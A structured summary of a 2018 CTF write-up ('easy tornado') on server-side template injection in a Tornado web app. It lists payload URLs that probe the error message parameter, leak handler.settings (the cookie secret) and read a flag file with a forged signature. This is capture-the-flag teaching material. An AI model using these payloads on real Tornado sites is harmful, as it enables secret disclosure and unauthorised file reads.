# easy tornado

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-963C198999F47B5D`
> Repository: susers/Writeups
> Original path: 2018/huwang/Web/easy tornado/Writeup.md
> Source: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2018/huwang/Web/easy%20tornado/Writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2018
**Difficulty:** 

## Description

Public 2018 write-up for easy tornado.

## Concept

Reproduce the documented solution for easy tornado and recover the flag.

## Objective

Reproduce the documented solution for easy tornado and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Steps
- Steps (command 2)
- Steps (command 3)

## Tools

file

## Phases

### analysis: Steps

Step 1 报错时的error参数存在模板注入 伪造签名读取flag

Documented artifact:
http://{target_ip}:30980/error?msg={{1^0}}

### analysis: Steps (command 2)

Step 1 报错时的error参数存在模板注入 伪造签名读取flag

Documented artifact:
http://{target_ip}:30980/error?msg={{handler.settings}}

### analysis: Steps (command 3)

Step 1 报错时的error参数存在模板注入 伪造签名读取flag

Documented artifact:
http://{target_ip}:30980/file?filename=/fllllllllllag&signature=7bae09c2c6e2f6aa34df7dbee23db960

## Source

- Repository: `susers/Writeups`
- Path: `2018/huwang/Web/easy tornado/Writeup.md`
- Commit: `2b7977525e55889777895ac24b38ec87ca923d70`
- URL: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2018/huwang/Web/easy%20tornado/Writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
